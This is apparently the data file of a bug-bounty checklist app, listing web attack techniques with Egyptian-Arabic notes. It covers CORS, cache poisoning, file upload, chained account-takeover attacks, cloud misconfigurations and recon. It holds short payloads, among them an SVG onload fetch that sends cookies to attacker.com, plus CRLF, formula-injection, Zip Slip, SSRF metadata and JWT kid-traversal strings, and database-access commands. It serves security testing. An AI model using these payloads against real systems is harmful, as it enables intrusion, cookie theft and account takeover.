{id:'hdr04',name:'Web Cache Poisoning — Unkeyed Headers',sev:'high',tags:['cache','poison'],desc:'تسميم الـ cache بـ headers غير مهمة',detail:`<ul><li>شوف لو الـ response بيعكس أي header + X-Cache: HIT</li><li>استخدم Param Miner (Burp)</li></ul>`},
{id:'hdr05',name:'CORS — Reflected Origin + Credentials',sev:'critical',tags:['cors','credentials'],desc:'CORS misconfiguration مع credentials',detail:`<ul><li><code>Origin: https://evil.com</code> → reflected + Allow-Credentials: true</li></ul>`},
{id:'hdr06',name:'CORS — Origin: null Bypass',sev:'high',tags:['cors'],desc:'الـ server بيقبل <code>Origin: null</code>',detail:`<ul><li>جرب: <code>Origin: null</code></li><li>الـ null origin بييجي من sandboxed iframes</li></ul>`},
{id:'hdr07',name:'Host Header Injection — Cache Poisoning',sev:'critical',tags:['host-header','cache'],desc:'Host header بيتعكس ويتخزن في cache',detail:`<ul><li>غير Host → الـ response بيعكسه في JS/HTML + يتخزن في cache</li></ul>`},
{id:'hdr08',name:'HTTP Response Splitting',sev:'high',tags:['crlf'],desc:'حقن CRLF في response headers',detail:`<ul><li><code>%0d%0aSet-Cookie:session=evil</code></li><li>الـ impact: session fixation, header injection</li></ul>`},
{id:'hdr09',name:'API Rate Limit Bypass via Headers',sev:'medium',tags:['rate-limit','bypass'],desc:'تجاوز rate limit بتغيير headers',detail:`<ul><li><code>X-Forwarded-For: 1.2.3.4</code></li><li>غير الـ IP في كل request</li></ul>`},
{id:'hdr10',name:'Request Smuggling → Cache Poisoning',sev:'critical',tags:['smuggling','cache'],desc:'استخدام request smuggling لتسميم الـ cache',detail:`<ul><li>Smuggle request بـ XSS payload يتخزن في الـ cache</li></ul>`},
{id:'hdr11',name:'Web Cache Deception',sev:'high',tags:['cache','bac'],desc:'خداع الـ cache لتخزين sensitive pages',detail:`<ul><li>الـ cache بيخزن /profile/settings.css اللي هو /profile/settings</li><li>ابعت رابط للـ victim: target.com/profile.css</li><li>الـ cache بيخزن الـ profile بتاعه</li></ul>`},
{id:'hdr12',name:'HTTP Request Tunneling via CONNECT',sev:'high',tags:['http','bypass'],desc:'استخدام HTTP CONNECT لـ tunneling',detail:`<ul><li>بعض الـ proxies بتسمح بـ CONNECT لـ any host</li><li>ممكن تتجاوز firewall rules</li></ul>`}
]}
,{id:'info',title:'Information Disclosure',icon:'🔍',color:'#0284c7',items:[
{id:'if01',name:'.git Directory Exposed → Source Code',sev:'critical',tags:['git','info-disclosure'],desc:'الـ .git folder accessible',detail:`<ul><li>جرب: <code>/.git/config</code></li><li>استخدم gitdumper</li><li>دور على: API keys, passwords, internal URLs</li></ul>`},
{id:'if02',name:'API Keys in JavaScript Files',sev:'critical',tags:['js','secrets'],desc:'secrets مخزنة في الـ frontend JS',detail:`<ul><li>دور على: api_key, secret, token, private</li><li>شوف source maps: app.js.map</li><li>استخدم trufflehog, secretfinder</li></ul>`},
{id:'if03',name:'GitHub Repos — Leaked Credentials',sev:'critical',tags:['github','secrets'],desc:'repos عامة بتحتوي على credentials',detail:`<ul><li>ابحث: <code>org:company-name password</code></li><li>استخدم trufflehog, gitleaks</li></ul>`},
{id:'if04',name:'Excessive Data Exposure in API Response',sev:'high',tags:['api','over-exposure'],desc:'الـ API بترجع fields أكتر من اللي المفروض',detail:`<ul><li>قارن الـ API response بالـ UI</li><li>دور على: password_hash, admin_flag, credit_card</li></ul>`},
{id:'if06',name:'Stack Trace / Error Messages',sev:'high',tags:['error','info-disclosure'],desc:'الـ stack trace بيكشف credentials أو internal IPs',detail:`<ul><li>ابعت malformed JSON, wrong types, missing fields</li></ul>`},
{id:'if07',name:'Wayback Machine — Old Secrets',sev:'high',tags:['recon','archive'],desc:'secrets قديمة في archives لسه شغالة',detail:`<ul><li>ابحث في web.archive.org</li><li>waybackurls target.com | grep .js</li></ul>`},
{id:'if08',name:'Cache — Sensitive Response Cached',sev:'high',tags:['cache','info-disclosure'],desc:'الـ server يخزن sensitive responses',detail:`<ul><li>شوف X-Cache: HIT</li><li>افتح من browser تاني (incognito)</li></ul>`},
{id:'if10',name:'Backup Files Exposed',sev:'high',tags:['backup','info-disclosure'],desc:'ملفات backup accessible',detail:`<ul><li>جرب: /.env, /backup.zip, /db.sql, /.DS_Store</li><li>جرب: /config.php.bak, /index.php~</li></ul>`},
{id:'if12',name:'phpinfo() Page Exposed',sev:'high',tags:['php','info-disclosure'],desc:'صفحة phpinfo() accessible',detail:`<ul><li>جرب: /phpinfo.php, /info.php, /test.php</li></ul>`},
{id:'if13',name:'Database Error Message Exposure',sev:'high',tags:['sqli','info-disclosure'],desc:'رسائل الخطأ بتكشف DB structure',detail:`<ul><li>جرب: single quote في كل input</li><li>لو ظهر SQL error = vulnerable</li></ul>`},
{id:'if14',name:'Terraform State File Exposed',sev:'critical',tags:['terraform','secrets'],desc:'Terraform state file بيحتوي على sensitive data',detail:`<ul><li>جرب: /terraform.tfstate, /terraform.tfstate.backup</li><li>يحتوي على: passwords, API keys, DB credentials</li></ul>`},
{id:'if15',name:'Exposed .env File',sev:'critical',tags:['secrets','info-disclosure'],desc:'ملف .env accessible',detail:`<ul><li>جرب: /.env, /.env.local, /.env.production</li><li>يحتوي على: DB credentials, API keys, secrets</li></ul>`},
{id:'if16',name:'CI/CD Secrets in Build Logs',sev:'critical',tags:['cicd','secrets'],desc:'Secrets مكشوفة في الـ CI/CD logs',detail:`<ul><li>شوف الـ build logs في GitHub Actions, CircleCI</li><li>دور على: masked secrets, API keys</li></ul>`}]}
,{id:'upload',title:'File Upload Attacks',icon:'📁',color:'#b91c1c',items:[
{id:'fu01',name:'PHP Shell via Content-Type Bypass',sev:'critical',tags:['file-upload','rce'],desc:'رفع PHP shell بتجاوز الـ Content-Type check',detail:`<ul><li>غير Content-Type لـ image/jpeg</li><li>Double extension: shell.php.jpg</li><li>Null byte: shell.php%00.jpg</li></ul>`},
{id:'fu02',name:'Stored XSS via SVG Upload',sev:'high',tags:['file-upload','xss'],desc:'رفع SVG يحتوي على XSS',detail:`<ul><li><code>&lt;svg onload="fetch('https://attacker.com/?c='+document.cookie)"&gt;&lt;/svg&gt;</code></li></ul>`},
{id:'fu03',name:'Zip Slip → Web Shell',sev:'critical',tags:['zip-slip','rce'],desc:'Zip file بيحتوي على path traversal',detail:`<ul><li>ضع في الـ zip: <code>../../webroot/shell.php</code></li><li>استخدم evilzip tool</li></ul>`},
{id:'fu04',name:'SSRF via PDF Generation',sev:'critical',tags:['ssrf','pdf'],desc:'HTML-to-PDF generator بيفتح URLs',detail:`<ul><li><code>&lt;iframe src="http://169.254.169.254/"&gt;&lt;/iframe&gt;</code></li></ul>`},
{id:'fu05',name:'XXE via SVG Upload',sev:'critical',tags:['xxe','svg'],desc:'SVG بيحتوي على XXE',detail:`<ul><li>XXE في SVG للـ file read أو SSRF</li></ul>`},
{id:'fu06',name:'Overwrite Critical Files via Path Traversal',sev:'critical',tags:['file-upload','path-traversal'],desc:'رفع ملف بـ path traversal في الـ filename',detail:`<ul><li>جرب: <code>../config.php</code></li><li>جرب: <code>../../../etc/cron.d/exploit</code></li></ul>`},
{id:'fu07',name:'ImageMagick RCE',sev:'critical',tags:['imagemagick','rce'],desc:'ثغرة في ImageMagick',detail:`<ul><li>CVE-2016-3714 (ImageTragick)</li></ul>`},
{id:'fu08',name:'Excel/CSV Formula Injection via Import',sev:'medium',tags:['excel','injection'],desc:'Import ملف Excel بـ formulas خبيثة',detail:`<ul><li>في خلية: <code>=cmd|'/C whoami'!A0</code></li></ul>`},
{id:'fu09',name:'Race Condition on Upload — Temp File Access',sev:'high',tags:['race-condition','file-upload'],desc:'استغلال الـ temp file قبل ما يتحذف',detail:`<ul><li>الـ server بيعمل upload ثم يتحقق ثم يحذف</li><li>في الـ race window: access الـ temp file</li></ul>`},
{id:'fu10',name:'File Upload — IDOR to Overwrite Other User Files',sev:'high',tags:['file-upload','idor'],desc:'IDOR على upload endpoint لاستبدال files بتاعة user تاني',detail:`<ul><li>جرب تغيير الـ user_id أو file_id في الـ upload request</li></ul>`}
]}
,{id:'chains',title:'Chained Attacks',icon:'⛓️',color:'#f59e0b',items:[
{id:'ch01',name:'Open Redirect → OAuth → ATO',sev:'critical',tags:['chain','open-redirect','oauth','ato'],desc:'Open redirect في نفس الـ domain = OAuth token theft',detail:`<ul><li>دور على open redirect في target.com</li><li>استخدمه في redirect_uri للـ OAuth</li><li>الـ provider بيقبله = token للأتاكر</li></ul>`},
{id:'ch02',name:'Subdomain Takeover → Cookie Theft → ATO',sev:'critical',tags:['chain','subdomain','ato'],desc:'Subdomain takeover = سرقة session cookies',detail:`<ul><li>خذ control على sub.target.com</li><li>Cookie بـ domain=.target.com = sub بيشوفه</li></ul>`},
{id:'ch03',name:'SSRF → AWS Metadata → Full Compromise',sev:'critical',tags:['chain','ssrf','aws','rce'],desc:'SSRF → IAM credentials → AWS account access',detail:`<ul><li>SSRF للـ metadata endpoint</li><li>امسك: AccessKeyId, SecretAccessKey, Token</li><li>استخدم AWS CLI</li></ul>`},
{id:'ch04',name:'XSS → CSRF → ATO',sev:'critical',tags:['chain','xss','csrf','ato'],desc:'Stored XSS بيعمل CSRF على sensitive actions',detail:`<ul><li>Payload: <code>fetch('/api/email',{method:'POST',body:'email=attacker'})</code></li></ul>`},
{id:'ch05',name:'Self-XSS + CSRF → Stored XSS on Victim',sev:'high',tags:['chain','xss','csrf'],desc:'Self-XSS بيتحول لـ stored XSS عبر CSRF',detail:`<ul><li>CSRF يخلي الـ victim يحط XSS في profile بتاعه</li></ul>`},
{id:'ch06',name:'CORS Misconfiguration → Credential Theft',sev:'critical',tags:['chain','cors','ato'],desc:'CORS مش صح = قراءة authenticated responses',detail:`<ul><li>CORS مع credentials = اقرأ الـ API responses من cross-origin</li></ul>`},
{id:'ch07',name:'Clickjacking → Email Change → Password Reset → ATO',sev:'critical',tags:['chain','clickjacking','ato'],desc:'سلسلة Clickjacking كاملة لـ ATO',detail:`<ul><li>iframe على change email → victim بيغير إيميله للأتاكر → password reset = ATO</li></ul>`},
{id:'ch08',name:'Account Pre-hijacking → OAuth Merge → ATO',sev:'critical',tags:['chain','oauth','ato'],desc:'إنشاء account unverified + OAuth merge',detail:`<ul><li>سجل بإيميل الـ victim → victim يسجل بـ OAuth → merge → ATO</li></ul>`},
{id:'ch09',name:'Host Header → Cache Poisoning → Mass XSS',sev:'critical',tags:['chain','host-header','cache','xss'],desc:'Host header بيتعكس في cache = XSS على كل users',detail:`<ul><li>Host header بيتعكس في JS/HTML + يتخزن في cache = mass XSS</li></ul>`},
{id:'ch10',name:'SQLi → Auth Bypass → Admin → RCE',sev:'critical',tags:['chain','sqli','rce'],desc:'SQL Injection → admin access → code execution',detail:`<ul><li>SQLi في login → admin panel → file upload → RCE</li></ul>`},
{id:'ch11',name:'IDOR → 2FA Disable → Password Reset → ATO',sev:'critical',tags:['chain','idor','2fa','ato'],desc:'IDOR على security settings → disable 2FA → ATO',detail:`<ul><li>PUT /users/victim/2fa {enabled:false} → password reset = ATO</li></ul>`},
{id:'ch12',name:'Mass Assignment → Privesc → Data Breach',sev:'critical',tags:['chain','mass-assignment','privesc'],desc:'Mass assignment لرفع الـ role → data breach',detail:`<ul><li>في profile update: role:admin → access لكل الـ users data</li></ul>`},
{id:'ch13',name:'Zip Slip → Web Shell → RCE',sev:'critical',tags:['chain','zip-slip','rce'],desc:'Zip Slip لكتابة web shell',detail:`<ul><li>../../webroot/shell.php في الـ zip → access مباشر</li></ul>`},
{id:'ch14',name:'SSRF → Redis → RCE via Gopher',sev:'critical',tags:['chain','ssrf','redis','rce'],desc:'SSRF → gopher:// → Redis → cron job → RCE',detail:`<ul><li>استخدم Gopherus tool لتوليد الـ gopher payloads</li></ul>`},
{id:'ch15',name:'JWT kid Path Traversal → Admin Token Forge',sev:'critical',tags:['chain','jwt','privesc'],desc:'kid path traversal → sign بـ empty string → admin',detail:`<ul><li>kid: ../../dev/null → sign بـ empty string → role:admin</li></ul>`},
{id:'ch16',name:'Subdomain Takeover → OAuth redirect_uri → ATO',sev:'critical',tags:['chain','subdomain','oauth','ato'],desc:'Subdomain takeover = valid OAuth redirect_uri',detail:`<ul><li>sub.target.com تحت سيطرتك = valid redirect_uri = OAuth token theft</li></ul>`},
{id:'ch17',name:'XXE → SSRF → Internal API → Data Exfil',sev:'critical',tags:['chain','xxe','ssrf'],desc:'XXE → SSRF → internal APIs → data theft',detail:`<ul><li>XXE → SSRF على internal-api.local → exfiltrate data عبر OOB DNS</li></ul>`},
{id:'ch18',name:'GraphQL Introspection → Hidden Mutation → Privesc',sev:'critical',tags:['chain','graphql','privesc'],desc:'Introspection → admin mutation → privilege escalation',detail:`<ul><li>Introspection → اكتشف mutation → نفذها كـ user عادي</li></ul>`},
{id:'ch19',name:'Dangling Markup → Token Theft → ATO',sev:'high',tags:['chain','dangling-markup','ato'],desc:'Dangling markup في reset email → token theft',detail:`<ul><li>حقن في name field → email client بيكمل الـ img tag → token للأتاكر</li></ul>`},
{id:'ch20',name:'IDOR Email Change → Password Reset → ATO',sev:'critical',tags:['chain','idor','ato'],desc:'سلسلة IDOR كاملة لـ ATO',detail:`<ul><li>IDOR على email change → غير إيميل الـ victim للأتاكر → password reset = ATO</li></ul>`},
{id:'ch21',name:'DNS Rebinding → SSRF Bypass → Internal Access',sev:'critical',tags:['chain','dns-rebinding','ssrf'],desc:'DNS rebinding لتجاوز SSRF filters',detail:`<ul><li>DNS record بيتغير من external IP لـ internal IP بعد الـ DNS check</li></ul>`},
{id:'ch22',name:'SSTI → RCE → Pivot Internal',sev:'critical',tags:['chain','ssti','rce'],desc:'SSTI → RCE → lateral movement',detail:`<ul><li>SSTI بيكشف credentials → يستخدمها في internal services</li></ul>`},
{id:'ch23',name:'File Upload + Path Traversal → Config Overwrite → RCE',sev:'critical',tags:['chain','file-upload','rce'],desc:'رفع ملف بـ path traversal يكتب config',detail:`<ul><li>../config.php = overwrite config بـ malicious code</li></ul>`},
{id:'ch24',name:'Clickjacking + postMessage → ATO',sev:'high',tags:['chain','clickjacking','postmessage'],desc:'Clickjacking لسرقة CSRF token عبر postMessage',detail:`<ul><li>iframe على صفحة فيها CSRF token</li><li>استخدام postMessage لقراءة الـ token</li></ul>`},
{id:'ch25',name:'Race + IDOR → Double Spend',sev:'critical',tags:['chain','race-condition','idor','financial'],desc:'Race condition + IDOR = double spend',detail:`<ul><li>Race condition على الـ payment + IDOR على الـ order ID</li></ul>`},
{id:'ch26',name:'NoSQL Injection → Auth Bypass → Admin → Data Exfil',sev:'critical',tags:['chain','nosql','ato','data-exfil'],desc:'NoSQL injection → admin access → data extraction',detail:`<ul><li>NoSQL في login → admin account → dump users collection</li></ul>`},
{id:'ch27',name:'SAML XSW → Privilege Escalation → Account Control',sev:'critical',tags:['chain','saml','privesc'],desc:'SAML XML signature wrapping → admin access',detail:`<ul><li>امسك SAML response → أضف admin assertion → بدل signature</li></ul>`},
{id:'ch28',name:'Open Redirect + SSRF = Internal Scan',sev:'high',tags:['chain','open-redirect','ssrf'],desc:'Open redirect في الـ app = SSRF bypass',detail:`<ul><li>ابعت SSRF request للـ open redirect endpoint</li><li>الـ server بيتبع الـ redirect لـ internal IP</li></ul>`}
]}
,{id:'ato_adv',title:'ATO — Advanced & Rare',icon:'🧬',color:'#f43f5e',items:[
{id:'adv01',name:'Account Merge — Unverified Email',sev:'critical',tags:['ato','account-merge'],desc:'دمج حسابات بدون التحقق من ownership',detail:`<ul><li>سجل بـ email/pass بإيميل الـ victim (unverified)</li><li>victim يسجل بـ OAuth = merge = ATO</li></ul>`},
{id:'adv02',name:'Magic Link — Token Leaked via Referrer',sev:'critical',tags:['ato','magic-link'],desc:'Magic login link بيتسرب لـ third-party',detail:`<ul><li>auth/magic?token=xyz → third-party scripts بيلاقوا الـ token في Referer</li></ul>`},
{id:'adv03',name:'Email Verification Skip via OAuth',sev:'high',tags:['ato','oauth','bypass'],desc:'سجل بـ email بدون verify ثم link OAuth',detail:`<ul><li>سجل بـ email (unverified) → في نفس الـ session: اربط Google OAuth بنفس الإيميل</li></ul>`},
{id:'adv04',name:'Account Deletion → Re-reg → Old Data Access',sev:'high',tags:['ato','account-deletion'],desc:'إعادة التسجيل بنفس الإيميل = وصول لبيانات قديمة',detail:`<ul><li>سجل → احذف → سجل تاني → هل الـ old data موجودة؟</li></ul>`},
{id:'adv06',name:'Account Lockout Bypass via Username Variation',sev:'high',tags:['ato','brute-force','bypass'],desc:'تجاوز الـ lockout بتغيير شكل الـ username',detail:`<ul><li>USER@x.com, user+tag@x.com, user@X.COM</li><li>مسافة في الأول: ' user@x.com'</li></ul>`},
{id:'adv07',name:'Password Reset Token Valid After Email Change',sev:'high',tags:['ato','password-reset'],desc:'الـ reset token بيفضل شغال بعد تغيير الـ email',detail:`<ul><li>اطلب reset link</li><li>غير الـ email</li><li>استخدم الـ reset link القديم</li></ul>`},
{id:'adv08',name:'OAuth Email Mismatch Attack',sev:'critical',tags:['ato','oauth'],desc:'الـ app بيثق في الـ email من الـ IdP بدون verify',detail:`<ul><li>أنشئ IdP account بإيميل الـ victim</li><li>الـ app بيثق في الـ email بدون التحقق = ATO</li></ul>`},
{id:'adv09',name:'JWT x5c Certificate Injection',sev:'critical',tags:['ato','jwt','x5c'],desc:'حقن self-signed certificate في x5c header',detail:`<ul><li>أنشئ self-signed cert</li><li>حط الـ public key في x5c header</li><li>وقع بالـ private key الخاص بيك</li></ul>`},
{id:'adv10',name:'JWT jwk Header Self-Signing',sev:'critical',tags:['ato','jwt','jwk'],desc:'حقن JWK في الـ token header',detail:`<ul><li>أنشئ RSA key pair</li><li>حط الـ public key في jwk header</li><li>وقع بالـ private key = الـ server بيقبل</li></ul>`},
{id:'adv11',name:'Email Change Without Old Email Verification',sev:'high',tags:['ato','email-change'],desc:'تغيير الإيميل بدون تأكيد من الإيميل القديم',detail:`<ul><li>غير الإيميل مباشرة بدون verification link للـ old email</li><li>الأتاكر ممكن يغير إيميل الـ victim لو عنده access جزئي</li></ul>`},
{id:'adv12',name:'Forced Browsing Pre-Auth Setup',sev:'high',tags:['ato','forced-browsing'],desc:'إكمال setup الـ account قبل الـ victim',detail:`<ul><li>بعض الـ apps بيبعتوا setup link للـ email</li><li>لو الأتاكر يقدر يكمل الـ setup = ATO</li></ul>`},
{id:'adv14',name:'Password in Plaintext in Email',sev:'high',tags:['ato','plaintext'],desc:'الـ app بيبعت الباسورد بـ plaintext في الـ email',detail:`<ul><li>سجل حساب جديد وشوف الـ welcome email</li><li>لو الباسورد في plaintext = الـ app بيخزنه plain</li></ul>`}
]}
,{id:'multitenant',title:'Multi-Tenancy Attacks',icon:'🏢',color:'#0f766e',items:[
{id:'mt01',name:'Cross-Tenant Data Access via Tenant ID Swap',sev:'critical',tags:['multi-tenancy','idor'],desc:'الوصول لبيانات organization تانية',detail:`<ul><li>دور على: X-Org-ID, workspace_id, tenant_id</li><li>بدل الـ ID بـ ID org تانية</li></ul>`},
{id:'mt02',name:'Subdomain Tenant Confusion',sev:'high',tags:['multi-tenancy','subdomain'],desc:'الـ session cookie شغال على subdomains مختلفة',detail:`<ul><li>سجل على company-a.app.com</li><li>حط الـ session cookie على company-b.app.com</li></ul>`},
{id:'mt03',name:'Cross-Org Invite Token Reuse',sev:'high',tags:['multi-tenancy','invite'],desc:'Invite token بتاع org A بيشتغل في org B',detail:`<ul><li>امسك invite token من org A → استخدمه على org B</li></ul>`},
{id:'mt04',name:'Shared Resource Cross-Org Visibility',sev:'high',tags:['multi-tenancy','info-disclosure'],desc:'Resources مشتركة بتكشف بيانات orgs تانية',detail:`<ul><li>Templates, marketplace items, public assets</li></ul>`},
{id:'mt05',name:'Tenant Admin → Super Admin Escalation',sev:'critical',tags:['multi-tenancy','privesc'],desc:'Tenant admin بيوصل لـ super admin functions',detail:`<ul><li>جرب: /api/superadmin/, /api/platform/</li></ul>`},
{id:'mt06',name:'Cross-Tenant API Key Usage',sev:'critical',tags:['multi-tenancy','api'],desc:'API key بتاعة org A بتشتغل على resources org B',detail:`<ul><li>استخدم API key بتاعتك على endpoints org تانية</li></ul>`},
{id:'mt07',name:'Tenant Isolation — JWT tenant_id Manipulation',sev:'critical',tags:['multi-tenancy','jwt'],desc:'تغيير tenant_id في الـ JWT claims',detail:`<ul><li>decode الـ JWT → غير tenant_id → أعد التوقيع لو ممكن</li><li>جرب algorithm confusion لتزوير الـ token</li></ul>`}
]}
,{id:'cloud',title:'Cloud & Infrastructure',icon:'☁️',color:'#0284c7',items:[
{id:'cl01',name:'AWS S3 Public Bucket',sev:'critical',tags:['aws','s3'],desc:'S3 bucket public read/write',detail:`<ul><li>aws s3 ls s3://bucket --no-sign-request</li></ul>`},
{id:'cl02',name:'AWS Access Keys in Source Code',sev:'critical',tags:['aws','secrets'],desc:'AWS keys في الـ source code',detail:`<ul><li>ابحث في GitHub: AKIA (AccessKeyId prefix)</li><li>استخدم truffleHog</li></ul>`},
{id:'cl03',name:'AWS — Role Assumption Abuse',sev:'critical',tags:['aws','iam'],desc:'استغلال IAM roles لـ privilege escalation',detail:`<ul><li>aws sts assume-role</li><li>ابحث عن overprivileged roles</li></ul>`},
{id:'cl04',name:'GCP Service Account Key Exposed',sev:'critical',tags:['gcp','secrets'],desc:'GCP service account key في الـ code',detail:`<ul><li>JSON key file في repos أو environment variables</li></ul>`},
{id:'cl05',name:'Kubernetes RBAC Misconfiguration',sev:'critical',tags:['kubernetes'],desc:'K8s RBAC مش مضبوط',detail:`<ul><li>kubectl get secrets --all-namespaces</li><li>Default service account overprivileged</li></ul>`},
{id:'cl06',name:'Docker Privileged Container Escape',sev:'critical',tags:['docker'],desc:'Container بـ --privileged flag = host access',detail:`<ul><li>mount الـ host filesystem</li><li>cgroups escape techniques</li></ul>`},
{id:'cl07',name:'Terraform State File Exposed',sev:'critical',tags:['terraform','secrets'],desc:'Terraform state file بيحتوي على sensitive data',detail:`<ul><li>جرب: /terraform.tfstate</li><li>يحتوي على: passwords, API keys, DB credentials</li></ul>`},
{id:'cl08',name:'CI/CD Pipeline Injection',sev:'critical',tags:['cicd','rce'],desc:'حقن commands في الـ CI/CD pipeline',detail:`<ul><li>في PR body أو branch names: حط CI/CD commands</li><li>بعض الـ pipelines بتنفذ الـ PR content</li></ul>`},
{id:'cl09',name:'Exposed .env File',sev:'critical',tags:['secrets'],desc:'ملف .env accessible',detail:`<ul><li>جرب: /.env, /.env.local, /.env.production</li></ul>`},
{id:'cl10',name:'Elasticsearch Unauthenticated',sev:'critical',tags:['elasticsearch'],desc:'Elasticsearch مكشوف',detail:`<ul><li>http://target.com:9200/_cat/indices</li></ul>`},
{id:'cl11',name:'Redis Exposed Without Auth',sev:'critical',tags:['redis'],desc:'Redis بدون authentication',detail:`<ul><li>redis-cli -h target.com:6379</li><li>جرب: INFO, KEYS *, GET session:*</li></ul>`},
{id:'cl12',name:'MongoDB Exposed Without Auth',sev:'critical',tags:['mongodb'],desc:'MongoDB بدون authentication',detail:`<ul><li>mongo target.com:27017</li><li>show dbs, use admin, db.users.find()</li></ul>`}
]}
,{id:'recon',title:'Recon-Based High Impact',icon:'🔭',color:'#4f46e5',items:[
{id:'rc_01',name:'Subdomain Takeover — Dangling CNAME',sev:'high',tags:['subdomain','takeover'],desc:'Subdomain بيشاور على service مش مسجل',detail:`<ul><li>دور على CNAME records لـ: GitHub Pages, Heroku, AWS S3</li><li>لو الـ CNAME target مش موجود = vulnerable</li><li>استخدم: nuclei, subjack</li></ul>`},
{id:'rc_02',name:'Subdomain Takeover — AWS S3 Bucket',sev:'critical',tags:['subdomain','takeover','aws'],desc:'Subdomain CNAME لـ S3 bucket مش موجود',detail:`<ul><li>CNAME → bucket.s3.amazonaws.com</li><li>Bucket مش موجود = انشئه وخذ control</li></ul>`},
{id:'rc_03',name:'Open Ports — Admin Panels',sev:'critical',tags:['recon','admin'],desc:'Admin panels على ports غير standard',detail:`<ul><li>جرب: :8080, :8443, :8888, :9090, :3000</li><li>Jenkins, Grafana, Kibana, Portainer</li></ul>`},
{id:'rc_04',name:'WAF Bypass via Encoding',sev:'high',tags:['waf','bypass'],desc:'تجاوز الـ WAF بـ encoding',detail:`<ul><li>URL encoding: <code>%27</code> بدل <code>'</code></li><li>Double encoding: <code>%2527</code></li><li>Unicode: <code>%ef%bc%87</code></li></ul>`},
{id:'rc_05',name:'Internal Endpoints via JS Analysis',sev:'high',tags:['recon','js'],desc:'اكتشاف internal endpoints من JS files',detail:`<ul><li>استخدم: linkfinder, getallurls</li><li>دور على: hardcoded URLs, API endpoints</li></ul>`},
{id:'rc_06',name:'Mobile App — Certificate Pinning Bypass',sev:'high',tags:['mobile','ssl-pinning'],desc:'تجاوز SSL pinning في الـ mobile app',detail:`<ul><li>استخدم: Frida, Objection</li><li>objection -g com.app.name explore → android sslpinning disable</li></ul>`},
{id:'rc_07',name:'Mobile App — Hardcoded Secrets in APK',sev:'critical',tags:['mobile','secrets'],desc:'الـ APK بيحتوي على secrets',detail:`<ul><li>apktool d app.apk</li><li>دور في strings.xml, config files</li><li>استخدم MobSF</li></ul>`},
{id:'rc_08',name:'DNS Zone Transfer',sev:'high',tags:['recon','dns'],desc:'استخراج كل الـ subdomains',detail:`<ul><li>dig axfr @nameserver target.com</li><li>لو ناجح = كل الـ internal DNS records مكشوفة</li></ul>`},
{id:'rc_09',name:'Parameter Discovery',sev:'high',tags:['recon','params'],desc:'اكتشاف hidden parameters',detail:`<ul><li>استخدم Param Miner (Burp extension)</li><li>جرب: ?debug=true, ?admin=1, ?test=1</li></ul>`},
{id:'rc_10',name:'Old Admin Panels — dirsearch',sev:'critical',tags:['recon','admin'],desc:'Admin panels قديمة لسه accessible',detail:`<ul><li>استخدم: dirsearch, feroxbuster</li><li>جرب: /phpmyadmin, /adminer, /wp-admin</li></ul>`},
{id:'rc_11',name:'GitHub Dork — Sensitive Info',sev:'critical',tags:['recon','github'],desc:'بيانات حساسة في GitHub',detail:`<ul><li>org:target password</li><li>org:target api_key OR api_secret</li><li>org:target BEGIN RSA PRIVATE KEY</li></ul>`},
{id:'rc_12',name:'Shodan/Censys — Exposed Services',sev:'high',tags:['recon','shodan'],desc:'اكتشاف exposed services عبر Shodan',detail:`<ul><li>ابحث عن: org:"company name" port:6379</li><li>ابحث عن: ssl:target.com</li></ul>`}
]}
,{id:'email_misc',title:'Email & Auth Miscellaneous',icon:'📧',color:'#1e40af',items:[
{id:'em01',name:'Email Unicode Normalization Bypass',sev:'high',tags:['email','unicode','ato'],desc:'استخدام Unicode characters مشابهة',detail:`<ul><li>admin@target.com موجود → جرب ädmin@target.com</li><li>جرب fullwidth @: admin＠target.com</li></ul>`},
{id:'em02',name:'SPF/DMARC Misconfiguration → Email Spoofing',sev:'high',tags:['email','spoofing'],desc:'إرسال emails بنفس domain الـ target',detail:`<ul><li>تحقق: dig TXT target.com للـ SPF</li><li>تحقق من DMARC policy</li><li>لو weak SPF = email spoofing</li></ul>`},
{id:'em03',name:'OTP Delivery to Wrong Channel',sev:'high',tags:['email','otp'],desc:'الـ OTP بيتبعت لـ channel مختلف',detail:`<ul><li>هل ممكن تغير channel delivery قبل الـ verify؟</li><li>هل ممكن تطلب OTP على رقم/email مختلف؟</li></ul>`},
{id:'em04',name:'Notification Email IDOR via Unsubscribe',sev:'medium',tags:['email','idor'],desc:'الـ unsubscribe link بيكشف user ID',detail:`<ul><li>شوف الـ unsubscribe link في الـ emails</li><li>غير الـ user ID لـ ID تاني</li></ul>`},
{id:'em05',name:'Email Change Without Old Email Notification',sev:'high',tags:['email-change','ato'],desc:'تغيير الإيميل بدون إشعار الـ old email',detail:`<ul><li>غير الإيميل وشوف لو الـ old email استلم notification</li><li>لو مفيش notification = victim مش هيعرف</li></ul>`}]}
,{id:'cors',title:'CORS Misconfigurations',icon:'🌉',color:'#0e7490',items:[
{id:'cors01',name:'CORS — Reflected Origin',sev:'critical',tags:['cors','ato'],desc:'الـ server بيعكس أي origin في Allow-Origin',detail:`<ul><li>ابعت: <code>Origin: https://evil.com</code></li><li>لو الـ response: <code>Access-Control-Allow-Origin: https://evil.com</code></li><li>لو كمان: <code>Access-Control-Allow-Credentials: true</code> = Critical</li></ul>`},
{id:'cors02',name:'CORS — null Origin Accepted',sev:'high',tags:['cors'],desc:'الـ server بيقبل Origin: null',detail:`<ul><li>جرب: <code>Origin: null</code></li><li>الـ null origin بييجي من sandboxed iframes</li><li>ممكن تستغله لقراءة authenticated responses</li></ul>`},
{id:'cors03',name:'CORS — Subdomain Wildcard',sev:'high',tags:['cors','subdomain'],desc:'الـ server بيقبل أي subdomain',detail:`<ul><li>جرب: <code>Origin: https://evil.target.com</code></li><li>جرب: <code>Origin: https://target.com.evil.com</code></li><li>لو بيقبل = XSS في أي subdomain = CORS bypass</li></ul>`},
{id:'cors04',name:'CORS — Regex Bypass',sev:'high',tags:['cors','bypass'],desc:'الـ regex validation ممكن يتخدع',detail:`<ul><li>جرب: <code>Origin: https://target.com.evil.com</code></li><li>جرب: <code>Origin: https://evil-target.com</code></li><li>جرب: <code>Origin: https://etarget.com</code></li></ul>`},
{id:'cors05',name:'CORS — HTTP Origin on HTTPS',sev:'high',tags:['cors','https'],desc:'الـ server بيقبل HTTP origin على HTTPS endpoint',detail:`<ul><li>جرب: <code>Origin: http://evil.com</code> على HTTPS endpoint</li><li>لو بيقبل = mixed content attack</li></ul>`},
{id:'cors06',name:'CORS — Pre-flight Bypass',sev:'high',tags:['cors','preflight'],desc:'تجاوز الـ CORS pre-flight check',detail:`<ul><li>بعض الـ simple requests مش بتحتاج pre-flight</li><li>GET/POST مع simple headers = no preflight</li><li>استخدمها لـ CSRF</li></ul>`},
